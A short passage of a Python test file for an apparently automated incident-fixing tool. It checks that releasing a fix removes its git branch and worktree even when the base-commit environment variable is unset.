    assert fix._confirm_fails(sb, "tests/t.py")[0] is ok


def test_release_needs_no_base_commit_env(rig, monkeypatch):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    r.worker().step()
    monkeypatch.delenv("AISRE_BASE_COMMIT", raising=False)
    f = fix.make_fixer(repo=r.repo, workdir=r.tmp / "work")  # no base, restarted worker
    f.release(r.db, iid, keep_branch=False)
    assert r.branches() == [] and not (r.tmp / "work" / f"fix_incident-{iid}-h{r.hids[0]}" / "wt").exists()
